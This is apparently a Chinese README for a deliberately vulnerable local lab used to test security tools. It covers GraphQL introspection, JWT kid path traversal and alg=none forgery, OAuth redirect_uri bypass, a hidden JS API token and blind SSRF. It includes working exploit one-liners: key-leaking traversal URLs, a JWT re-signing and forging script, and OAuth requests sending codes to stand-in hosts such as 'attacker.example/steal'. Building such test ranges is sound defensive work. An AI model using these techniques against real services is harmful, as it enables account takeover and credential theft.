# AIAS L1 变体靶场（aias-lab-l1）

> **故意有漏洞的本地靶场。只进 `sentinel-net` + 宿主回环用途，不进生产、不进公网。**
> 目的：给 P12-A 感知工具（GraphQL / JWT / OAuth / JS / 盲 SSRF）提供**可重复、可断言**的
> 在线目标，支撑验收等级 **L4「未知/变体靶场」**（首杀率 = 命中/总数）。

- 契约：`docs/contracts/v8/P5-P6-P12A-CONTRACT.md` §7
- 容器：`aias-lab-l1`（单容器，FastAPI + uvicorn，端口 `18100`）
- 变体：所有端点都接受 `variant=a|b`，同一容器提供两套目标行为
- flag：四类 flag 每次**进程启动随机生成**，格式 `flag{...}`，只能从对应漏洞路径
  或验收专用 `/flag/{name}` 取到

---

## 1. 一条命令起 / 停

```powershell
# 起（build + up + 等 healthy + 从 aias-ai 验证可达），退出码 0 = 就绪
powershell -NoProfile -ExecutionPolicy Bypass -File scripts\labs\start_lab_l1.ps1

# 镜像已构建过时跳过 build
powershell -NoProfile -ExecutionPolicy Bypass -File scripts\labs\start_lab_l1.ps1 -NoBuild

# 手工等价命令
cd D:\projects\AIAS\labs\L1
docker compose -f docker-compose.lab-l1.yml build
docker compose -f docker-compose.lab-l1.yml up -d
docker ps --filter name=aias-lab-l1

# 停 / 重建（重建后所有 flag 变化，首杀脚本无需改）
docker compose -f docker-compose.lab-l1.yml down
docker compose -f docker-compose.lab-l1.yml up -d --force-recreate
```

网络：compose 同时挂 `aias-lab-l1_default`（宿主端口映射用）与 `sentinel-net`（external，
`aias-ai` / `aias-backend` 用）。端口按任务口径 `18100:18100`，宿主侧是本机所有网卡；
如果这台机器不是独占的，建议在 Windows 防火墙把 18100 限制到本机。

---

## 2. 可达地址（实测）

| 来源 | URL | 实测 |
|---|---|---|
| 宿主 | `http://127.0.0.1:18100` | 200 `{"status":"ok","variants":["a","b"]}` |
| `aias-ai` 容器（sentinel-net） | `http://lab-l1:18100` | 200，同上 |
| `aias-backend` 容器（sentinel-net） | `http://lab-l1:18100` | 200，同上 |
| 容器名别名 | `http://aias-lab-l1:18100` | 200（与 `lab-l1` 等价，DNS 两者都可解析） |
| `sentinel-net` IP | `172.19.0.11`（每次重建可能变，用 `docker inspect` 取） | 200 |

实测命令：

```powershell
docker exec aias-ai python -c "import httpx; print(httpx.get('http://lab-l1:18100/healthz', timeout=5).json())"
docker exec aias-backend curl -s -m 5 http://lab-l1:18100/healthz
```

> 验收/基准侧统一用 `http://lab-l1:18100`（服务名），不要硬编码容器 IP。

---

## 3. 端点与预期利用方式（工具名级）

所有端点都接受 `variant=a|b`（`/healthz`、`/app.js`、`/ssrf`、`/flag`、`/oauth/callback`
的 variant 只做参数一致性校验，不改变行为）。

### 3.1 `GET /healthz`

返回 `{"status":"ok","variants":["a","b"]}`；compose healthcheck 用它。

### 3.2 GraphQL：`POST /graphql?variant=a|b`

请求体 `{"query": "<GraphQL>"}`。

| 变体 | 行为 | 利用/工具 |
|---|---|---|
| a | `__schema` introspection **开启**，`Query` 下暴露隐藏字段 `flag_graphql` | `graphql_schema_dump`（P12-A）/ `curl` / 任意 introspection 客户端：先 dump schema 找到 `flag_graphql`，再 `{"query":"{ flag_graphql }"}` 取值 |
| b | `__schema` → `"introspection disabled"`；`__type(name:"Query"){fields{name}}` 仍可用 | 同上工具：识别 introspection 关闭，用 `__type` 枚举字段名，再查 `{ flag_graphql }` |

`flag_graphql = flag{graphql_introspection_<rand>}`（按契约前缀）。

```powershell
# PowerShell 5.1 把 JSON 交给 curl.exe 会吞掉内层双引号（收到 {query:...} → invalid JSON），
# 用 Invoke-RestMethod / python 更稳：
Invoke-RestMethod -Method Post -Uri "http://127.0.0.1:18100/graphql?variant=a" `
  -ContentType "application/json" `
  -Body '{"query":"{__schema{types{name fields{name}}}}"}'
```

> introspection 响应是**手写子集**（Query/User/String/Int/Boolean/ID），字段/类型键齐全，
> 不含 `__Schema` 等内省元类型；按字段名解析的工具足够，严格 `buildClientSchema` 会嫌少。

### 3.3 JWT：`POST /jwt/login` → `GET /jwt/admin`

`POST /jwt/login?variant=a|b` 返回 `{"token":"<JWT>", ...}`，header 带 `kid`。

| 变体 | 登录 token | 缺陷 | 利用/工具 |
|---|---|---|---|
| a | `header.kid = "../../jwks/../secret"` | `GET /jwks/{kid}` 直接把 kid 拼到 `/lab/jwks/keys` 下读文件 → 目录遍历读到 `/lab/secret`（HMAC 密钥，32 hex） | `jwt_inspect` 判定 `kid_traversal`；`curl --path-as-is` / URL 编码 `%2e%2e` 读密钥；`jwt_forge` 用泄露密钥重签 `role=admin` → `GET /jwt/admin` 200 |
| b | `header.kid = "default.json"` | `/jwks` 挡穿越（403），但 `GET /jwt/admin` 接受 `alg=none`（空签名） | `jwt_inspect` 判定 `alg_none`；`jwt_forge` 造 `{"alg":"none"}.{"role":"admin"}.` → 200 |

`/jwt/admin` 要求 `Authorization: Bearer <token>` 且 payload `role=admin`；登录发的
低权 token（`role=user`）一律 401 —— 这是负向对照，防止“不利用也拿 flag”。

```powershell
# variant=a：读密钥（%2e%2e 防客户端做 dot-segment 归一化）
curl.exe -s "http://127.0.0.1:18100/jwks/%2e%2e/%2e%2e/jwks/%2e%2e/secret?variant=a"
# 变体 b 的 alg=none 伪造：header.payload. （结尾留空签名）
```

> `jwt_tool -X a` 之类工具对 b 变体可用；a 变体是**密钥文件泄露**，不需要爆破
> （`hashcat -m 16500` 不是本靶点的预期路径，但打不中也算负向）。

### 3.4 OAuth：`GET /oauth/authorize` → `GET /oauth/callback`

| 变体 | 校验 | 绕过 | 工具 |
|---|---|---|---|
| a | `redirect_uri` 只用 `startswith("https://lab.")` 前缀校验 | `https://lab.evil.test/steal` 通过 → 302，`Location` 带 `code=flag_oauth` | `oauth_flow_map`（P12-A）：枚举 redirect_uri 变体，判定“前缀匹配”；`curl -i` 不跟随重定向看 Location |
| b | **完全不校验** redirect_uri | `https://attacker.example/steal` 也 302 带 code | 同上，判定“通配/无校验” |

`GET /oauth/callback?code=&state=` 回显 `{code,state}`（验证 code 真能落到攻击者回调）。
`flag_oauth = flag{oauth_redirect_<rand>}`。

```powershell
curl.exe -i -s "http://127.0.0.1:18100/oauth/authorize?variant=a&client_id=lab-web&redirect_uri=https%3A%2F%2Flab.evil.test%2Fsteal&state=xyz"
```

负向：`redirect_uri=https://evil.example/steal` 在 a 变体返回 400。

### 3.5 前端 JS 与隐藏 API：`GET /app.js` → `GET /api/v1/internal/debug`

- `/app.js` 是构建后的前端包，内含隐藏接口路径 `/api/v1/internal/debug` 和
  `BUILD_TOKENS`：**两个** `sk-lab-<16 hex>` 候选（一个有效、一个已轮换的诱饵）。
- `/api/v1/internal/debug` 需要 `X-Lab-Token: <有效 token>`（也接受 `Authorization: Bearer`），
  返回 `{"flag": flag_js}`；无 token → 401，带 `Referer: .../app.js` 时响应头给
  `X-Lab-Hint: look at BUILD_TOKENS in /app.js`。

工具：`js_api_extract`（P12-A）提取端点与硬编码密钥候选；`katana` / `gau` / 浏览器
DevTools 也能拿到同一份 JS。`flag_js = flag{js_hidden_api_<rand>}`。

```powershell
curl.exe -s "http://127.0.0.1:18100/app.js" | Select-String "sk-lab-"
```

### 3.6 盲 SSRF：`GET /ssrf?url=`

服务端用 httpx 真发 `GET url`（超时 5s、不跟随重定向），**无论结果都只回**
`{"ok":true,"fetched":true}`，不回显状态码/响应体/错误 —— 盲打，只能靠 OOB 回连确认。

工具：P6 `oob_probe` 拿 token 模板 → 把 `http://<oob-host>:<port>/oob/http/<token>`
（或 DNS `http://<token>.oob.local/`）塞进 `url` → `oob_poll` 取回调。
外部工具等价物：`interactsh-client`、Burp Collaborator。

```powershell
# 本机自证：服务端会请求 /oob/http/<token>（该路径本身 404，但请求真的发出去了）
curl.exe -s "http://127.0.0.1:18100/ssrf?url=http%3A%2F%2F127.0.0.1%3A18100%2Foob%2Fhttp%2Fp6-03-probe"
```

> `GET /_lab/ssrf_hits` 是**验收专用探针**（最近 50 条服务端出站记录），不属于靶点契约；
> 工具/基准不应该依赖它，它只用于 verify 脚本证明“盲”SSRF 真发了请求。

### 3.7 `GET /flag/{name}`（验收专用）

`name ∈ graphql|jwt|oauth|js`，返回 `{"name","flag","lab"}`；未知 name → 404。
用于断言“漏洞路径拿到的 flag == 运行时 flag”，**不是**给工具走的利用路径。

---

## 4. 变体差异矩阵（L4 “防背答案”）

| 能力 | variant=a | variant=b |
|---|---|---|
| GraphQL introspection | 开启，`__schema` 直接可用 | 关闭（`"introspection disabled"`），`__type` 仍可枚举字段 |
| JWT 提权 | `kid` 目录遍历读密钥 → HS256 重签 | `alg=none` 空签名伪造；`/jwks` 拦穿越（403） |
| OAuth 回调校验 | `startswith("https://lab.")` 前缀绕过 | 完全不校验（开放重定向） |
| JS 隐藏 API | 同一份 JS（候选 token 一真一诱饵） | 同上 |
| 盲 SSRF | 同一实现（只看 OOB 回连） | 同上 |

首杀率按变体分别统计：`命中/5`，全 PASS 记 `5/5 (100%)`。

---

## 5. 验证（必须真跑）

```powershell
cd D:\projects\AIAS
python scripts\labs\verify_lab_l1.py
```

脚本行为（httpx，`follow_redirects=False`）：

1. 等 `/healthz` 变 ok，校验 `variants == ["a","b"]`；
2. 对 `variant=a` 与 `variant=b` 各跑 5 项，全部走漏洞路径：
   introspection→隐藏字段、kid 遍历→重签、alg=none→伪造、OAuth 302→code、JS 候选→隐藏 API、
   盲 SSRF→服务端回连探针；
3. 每项打印 `[PASS]/[FAIL]` 与证据（flag/code/回连记录），最后打印
   `首杀率 variant=a: x/5`、`首杀率 variant=b: x/5`、总通过数；
4. 退出码：`0` = 10/10，`1` = 有失败/靶场不可达。

2026-12-09 夜跑实测（容器重建后）：

```text
== AIAS L1 变体靶场 — 首杀验证（L4） ==
base = http://127.0.0.1:18100
healthz = {"status": "ok", "variants": ["a", "b"]}

[variant=a]
  [PASS] graphql  introspection 暴露 flag_graphql → flag{graphql_introspection_e1dacd38c1922e9c}
  [PASS] jwt      kid 遍历读到 32 字节密钥 → 重签 HS256 → flag{jwt_admin_ba6a9b8af34c5d6b}
  [PASS] oauth    startswith 前缀绕过 → 302 https://lab.evil.test/steal?code=flag%7Boauth_redirect_5411dd7eb1ed11f5%7D&state=xyz
  [PASS] js       从 app.js 提取 2 个候选，命中 sk-lab-c9ae3edcc47e4dba → flag{js_hidden_api_b2cc4f3bfd8715be}
  [PASS] ssrf     盲回包 {'ok': True, 'fetched': True}；服务端回连 http://127.0.0.1:18100/healthz → status=200
  首杀率 variant=a: 5/5 (100%)

[variant=b]
  [PASS] graphql  introspection disabled + __type 提示 → flag{graphql_introspection_e1dacd38c1922e9c}
  [PASS] jwt      alg=none 伪造 role=admin → flag{jwt_admin_ba6a9b8af34c5d6b}
  [PASS] oauth    任意 redirect_uri → 302 https://attacker.example/steal?code=flag%7Boauth_redirect_5411dd7eb1ed11f5%7D&state=xyz
  [PASS] js       从 app.js 提取 2 个候选，命中 sk-lab-c9ae3edcc47e4dba → flag{js_hidden_api_b2cc4f3bfd8715be}
  [PASS] ssrf     盲回包 {'ok': True, 'fetched': True}；服务端回连 http://127.0.0.1:18100/healthz → status=200
  首杀率 variant=b: 5/5 (100%)

== 汇总 ==
  变体 a 首杀率: 5/5
  变体 b 首杀率: 5/5
  总通过: 10/10
RESULT PASS  10/10（a=5/5, b=5/5）
```

重启一次容器 flag 会全变（随机性证据）：

```text
重建前: flag{graphql_introspection_be24756c8f08983b} / flag{jwt_admin_7dc7d9cfab473014}
重建后: flag{graphql_introspection_e1dacd38c1922e9c} / flag{jwt_admin_ba6a9b8af34c5d6b}
```

### 5.1 P12-A 真工具验收（lead 的 `scripts/e2e/verify_p12a_lab.py`，在 aias-ai 内跑）

> 这条不是靶场自测，而是**真工具打靶场**：`graphql_schema_dump` / `jwt_inspect` /
> `jwt_forge` / `oauth_flow_map` / `js_api_extract` 的 handler 在 ai 进程里直接调用。

```powershell
docker exec -w /app -e PYTHONPATH=/app -e ALLOW_INTERNAL_TARGETS=1 aias-ai python scripts/e2e/verify_p12a_lab.py
```

2026-12-09 夜跑实测：`PASS=17 FAIL=0 kill_rate=4/4`，exit 0。分项摘录：

```text
[PASS] P12A-01 5 个工具 schema 齐全且 handler 对齐
[PASS] P12A-02 variant=a introspection 开启 → 6 types / 3 queries，发现 flag_graphql
[PASS] P12A-02 variant=b introspection 关闭，但 __type 半盲探测拿到 3 个字段
[PASS] P12A-03 variant=a kid 遍历 → secret_len=32 → 重签 → /jwt/admin 200
[PASS] P12A-03 variant=b alg=none → /jwt/admin 200
[PASS] P12A-04 variant=a verdict=prefix_bypass / variant=b verdict=open + 302 code
[PASS] P12A-05 app.js 提取 /api/v1/internal/debug + 2 个 sk-lab 候选（一真一诱饵）→ flag
summary: PASS=17 FAIL=0 kill_rate=4/4
```

---

## 6. 给 acceptance matrix 的可复现命令（lead 回填用）

> 工具编号映射以 `docs/acceptance/matrix.json` 为准；下面按**工具**各给一条，
> 命令整条可粘贴进 matrix 的 `command`，`expect` 见各行。失败时 python 断言非零退出。

```powershell
# P12A-02 graphql_schema_dump：variant=a 的 __schema 暴露隐藏字段
python -c "import httpx; r=httpx.post('http://127.0.0.1:18100/graphql?variant=a', json={'query':'{__schema{types{name kind fields{name}}}}'}, timeout=10); assert r.status_code==200 and 'flag_graphql' in r.text, r.text; print('PASS graphql_schema_dump: flag_graphql exposed')"

# P12A-03 jwt_inspect：登录 token 的 kid 是目录遍历形态，且 /jwks 真能读到 32 字节密钥
python -c "import httpx,base64,json; t=httpx.post('http://127.0.0.1:18100/jwt/login?variant=a',timeout=10).json()['token']; h=json.loads(base64.urlsafe_b64decode(t.split('.')[0]+'==')); r=httpx.get('http://127.0.0.1:18100/jwks/%2e%2e/%2e%2e/jwks/%2e%2e/secret',timeout=10); assert h.get('kid')=='../../jwks/../secret' and r.status_code==200 and len(r.text.strip())==32; print('PASS jwt_inspect: kid traversal -> 32-byte secret')"

# P12A-03b jwt_forge：a 用泄露密钥重签 HS256，b 用 alg=none，都拿到 flag
python -c "import httpx,base64,json,hmac,hashlib,time; b='http://127.0.0.1:18100'; e=lambda d: base64.urlsafe_b64encode(d).rstrip(b'=').decode(); s=httpx.get(b+'/jwks/%2e%2e/%2e%2e/jwks/%2e%2e/secret',timeout=10).text.strip(); p={'sub':'admin','role':'admin','exp':int(time.time())+600}; h={'alg':'HS256','typ':'JWT','kid':'../../jwks/../secret'}; h64=e(json.dumps(h,separators=(',',':')).encode()); p64=e(json.dumps(p,separators=(',',':')).encode()); sig=e(hmac.new(s.encode(),(h64+'.'+p64).encode(),hashlib.sha256).digest()); r=httpx.get(b+'/jwt/admin?variant=a',headers={'Authorization':'Bearer '+h64+'.'+p64+'.'+sig},timeout=10); assert r.status_code==200 and r.json()['flag'].startswith('flag{jwt_admin_'), r.text; n=e(json.dumps({'alg':'none','typ':'JWT'},separators=(',',':')).encode())+'.'+p64+'.'; r2=httpx.get(b+'/jwt/admin?variant=b',headers={'Authorization':'Bearer '+n},timeout=10); assert r2.status_code==200, r2.text; print('PASS jwt_forge: HS256(kid leak) + alg=none')"

# P12A-04 oauth_flow_map：a 前缀绕过 / b 完全开放，302 里带 flag code；未注册回调在 a 被拒
python -c "import httpx,urllib.parse; b='http://127.0.0.1:18100'; q=lambda v,u: httpx.get(b+'/oauth/authorize',params={'variant':v,'client_id':'lab-web','redirect_uri':u,'state':'xyz'},timeout=10,follow_redirects=False); bad=q('a','https://evil.example/steal'); assert bad.status_code==400, bad.status_code; ra=q('a','https://lab.evil.test/steal'); rb=q('b','https://attacker.example/steal'); assert ra.status_code==302 and rb.status_code==302; ca=dict(urllib.parse.parse_qsl(urllib.parse.urlsplit(ra.headers['location']).query))['code']; assert ca.startswith('flag{oauth_redirect_'), ca; print('PASS oauth_flow_map: prefix bypass + open redirect')"

# P12A-05 js_api_extract：从 app.js 提隐藏 API / 候选 token，用它打内部接口拿 flag
python -c "import httpx,re; b='http://127.0.0.1:18100'; js=httpx.get(b+'/app.js',timeout=10).text; assert '/api/v1/internal/debug' in js; ts=list(dict.fromkeys(re.findall(r'sk-lab-[0-9a-f]{6,32}',js))); assert len(ts)>=2; ok=[t for t in ts if httpx.get(b+'/api/v1/internal/debug',headers={'X-Lab-Token':t},timeout=10).status_code==200]; assert ok and httpx.get(b+'/api/v1/internal/debug',headers={'X-Lab-Token':ok[0]},timeout=10).json()['flag'].startswith('flag{js_hidden_api_'); print('PASS js_api_extract: hidden API + token -> flag')"

# P6-03 盲 SSRF → 真 OOB 回连：在 aias-ai 内分配 OOB token，让 lab 真发请求，
# 再从 P6 OOB 存储断言回调落库（lab 回包没有上游内容，证据只能来自 OOB 侧）。
docker exec -w /app -e PYTHONPATH=/app aias-ai python scripts/labs/verify_p6_03_ssrf_oob.py

# 无 OOB 依赖时的纯靶场自证：/ssrf 只回 {"ok":true,"fetched":true}，用 /_lab/ssrf_hits 看出站记录
python -c "import httpx; b='http://127.0.0.1:18100'; r=httpx.get(b+'/ssrf',params={'url':b+'/oob/http/p6-03-probe'},timeout=10); assert r.json()=={'ok':True,'fetched':True}, r.text; last=httpx.get(b+'/_lab/ssrf_hits',timeout=10).json()['hits'][-1]; assert last['url'].endswith('/oob/http/p6-03-probe') and last['ok']; print('PASS blind ssrf: server-side fetch recorded, response blind')"
```

全部命令都基于当前运行的容器；`docker compose ... down/up` 后 flag 变了、命令不用改。

---

## 7. 设计口径与已知限制（DECISIONS）

1. **flag 命名**：契约只固定 GraphQL 前缀 `flag{graphql_introspection_<rand>}`；其余用
   `flag{jwt_admin_<rand>}` / `flag{oauth_redirect_<rand>}` / `flag{js_hidden_api_<rand>}`，
   便于 grep 与 matrix 断言。
2. **`/jwt/admin` 强制 `role=admin`**：否则登录 token 直接出 flag，“低权 token 不能拿 flag”
   的负向对照失效；verify 里有这条负向断言。
3. **`/jwks` 按 variant 分叉**：a 允许目录穿越（读 `/lab/secret`），b 返回 403；b 变体的
   预期路径是 `alg=none`。这样变体差异是可判定的，而不是“随便哪条都能过”。
4. **OAuth a 的前缀**：契约只说“前缀匹配”，具体注册前缀写死为 `https://lab.`（并保留
   `https://lab.trusted.example/callback` 的完整前缀常量），绕过样例 `https://lab.evil.test`。
5. **额外端点 `/_lab/ssrf_hits`**：仅验收探针，用来证明“盲”SSRF 真发了请求；不属于契约，
   基准/工具不应依赖。`/ssrf` 的回包严格是 `{"ok":true,"fetched":true}`。
6. **GraphQL introspection 是手写子集**：覆盖 Query/User + 标量，字段键齐全；不含
   `__Schema`/`__Type` 元类型。b 变体的 `__type` 提示是设计的一部分（契约要求）。
7. **端口绑定**：任务要求 `18100:18100`（compose 默认绑所有网卡），与旧 `labs/docker-compose.labs.yml`
   的 `127.0.0.1:18080` 不同；本文件是独立 compose project（`aias-lab-l1`），不复用旧网络标签。
8. **PowerShell 5.1 的 curl JSON 引号问题**：`curl.exe --data-raw '{"query":...}'` 在 PS 5.1 下
   会把内层双引号吞掉，服务端收到非法 JSON；文档里的 POST 示例统一用 `Invoke-RestMethod`
   或 python，GET 示例仍用 curl。
9. **curl 进镜像**：`python:3.11-slim` 不带 curl，Dockerfile 里 apt 装 curl 只为 healthcheck；
   pip 默认走 pypi.org，可用 `--build-arg PIP_INDEX_URL=<镜像源>` 覆盖（compose 从宿主
   `PIP_INDEX_URL` 透传）。
10. **容器名前缀**：`aias-*` 是任务要求；服务名 `lab-l1` 与容器名 `aias-lab-l1` 在
    `sentinel-net` 上都能解析（实测）。
11. **不写 docs/**：证据 JSON 由 lead 落在 `docs/evidence/acceptance/`；本目录只提供命令与
    原始输出，便于复跑。
12. **P6-03 链路已打通**：`scripts/labs/verify_p6_03_ssrf_oob.py`（在 aias-ai 内跑）分配 OOB
    token → lab `/ssrf` 真发 `http://aias-ai:8100/oob/http/<token>/ssrf-probe?x=p6-03` →
    OOB 存储 `count=1, protocol=http, source_ip=172.19.0.11`（lab 容器 IP）→ 4/4 PASS。
    依赖 ai 容器里的 `INTERNAL_API_TOKEN`；`/_lab/ssrf_hits` 只是靶场侧自证，不替代它。

已知限制：introspection 子集对严格 schema builder 不完整；`/flags` 只给四类 flag；
`/ssrf` 不做 egress 限制（靶场故意的），因此**不要**把它接到公网可达的宿主机。

---

## 8. 文件清单

```text
labs/L1/app.py                      FastAPI 靶场（全部端点 + a/b 变体 + 随机 flag）
labs/L1/requirements.txt            fastapi / uvicorn / httpx 固定版本
labs/L1/Dockerfile                  python:3.11-slim + curl(healthcheck) + uvicorn
labs/L1/docker-compose.lab-l1.yml   单服务 lab-l1 / aias-lab-l1，18100:18100，sentinel-net
labs/L1/.dockerignore               构建上下文排除
scripts/labs/verify_lab_l1.py       httpx 首杀验证（10 项 + 每变体首杀率 + 退出码）
scripts/labs/start_lab_l1.ps1       一条命令 build+up+healthy+容器间可达性
scripts/labs/verify_p6_03_ssrf_oob.py  P6-03 盲 SSRF→真 OOB 回调断言（在 aias-ai 内跑）
```
